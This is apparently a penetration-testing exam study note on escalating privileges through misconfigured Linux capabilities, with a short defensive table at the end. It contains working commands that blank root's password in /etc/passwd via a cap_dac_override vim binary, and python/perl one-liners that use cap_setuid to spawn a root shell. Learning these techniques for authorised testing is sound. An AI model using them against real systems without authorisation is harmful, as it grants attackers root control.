```markdown
---
tags:
  - cpts
  - penetration-testing
  - capabilities
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# 🎭 Capabilities

> **🎯 Objective:** Understand and exploit Linux capabilities for privilege escalation.

---

## 📋 Overview

Linux capabilities provide fine-grained privileges to processes. Misconfigured capabilities on binaries can be exploited for privilege escalation without requiring SUID bits.

**Key Concepts:**
- Linux capabilities
- Privilege Escalation via Capabilities
- Common Exploitation Techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Search all common binary directories
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \; 2>/dev/null

# System-wide capability search
getcap -r / 2>/dev/null
```

### Service-Specific Enumeration
```bash
# Example output:
# /usr/bin/vim.basic = cap_dac_override+eip
# /usr/bin/ping = cap_net_raw+ep
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Binaries with `cap_setuid` | Full control over UID manipulation | High |
| Binaries with `cap_dac_override` | Bypass file permissions | Critical |
| Binaries with `cap_sys_admin` | Broad administrative privileges | Critical |

### Misconfiguration Checklist
- [ ] Binaries with `cap_setuid`
- [ ] Binaries with `cap_dac_override`
- [ ] Binaries with `cap_sys_admin`

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: cap_dac_override (File Permission Bypass)
```bash
# If vim.basic has cap_dac_override
/usr/bin/vim.basic /etc/passwd

# Remove 'x' from root line:
# Before: root:x:0:0:root:/root:/bin/bash
# After:  root::0:0:root:/root:/bin/bash

# Switch to root (no password required)
su root
```

### Attack Vector 2: cap_setuid (UID Manipulation)
```bash
# If python has cap_setuid
python -c "import os; os.setuid(0); os.system('/bin/bash')"

# If perl has cap_setuid  
perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/bash";'
```

### Attack Vector 3: cap_sys_admin (Administrative Access)
```bash
# Can mount filesystems, modify kernel parameters
mount -o bind /etc /tmp/etc  # Bind mount for manipulation
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Non-interactive file editing with cap_dac_override
echo -e ':%s/^root:[^:]*:/root::/\nwq!' | /usr/bin/vim.basic -es /etc/passwd

# Verify change
cat /etc/passwd | head -n1
# Output: root::0:0:root:/root:/bin/bash

# Escalate to root
su root  # No password required
```

### Persistence & Lateral Movement
```bash
# Python/Interpreter Capabilities
getcap $(which python python3) 2>/dev/null | while read line; do
    echo $line
done

python -c "import os; os.setuid(0); os.execl('/bin/bash', 'bash')"
```

---

## 🗺️ Exam Mental Model

```text
Capabilities -> Fine-grained Privileges -> Misconfigured Binaries -> Exploitation Paths
```

> [!SUCCESS] Capabilities Rule of Thumb
> Look for binaries with `cap_dac_override`, `cap_setuid`, and `cap_sys_admin` capabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation via cap_dac_override | Monitor file system changes | Remove unnecessary capabilities from binaries |
| Exploitation via cap_setuid | Audit setuid/setgid binaries | Restrict capabilities to only necessary processes |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Linux capabilities provide fine-grained control over process privileges.
> 2. Misconfigured capabilities can be exploited for privilege escalation.
> 3. Common dangerous capabilities include `cap_dac_override`, `cap_setuid`, and `cap_sys_admin`.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[SUID Binaries]]
- [[File Permissions]]

---

## 🧪 Practice

- [ ] HTB Room: Capabilities
- [ ] CTF Challenge: Exploit cap_dac_override
- [ ] Reproduce exploit manually without tools
```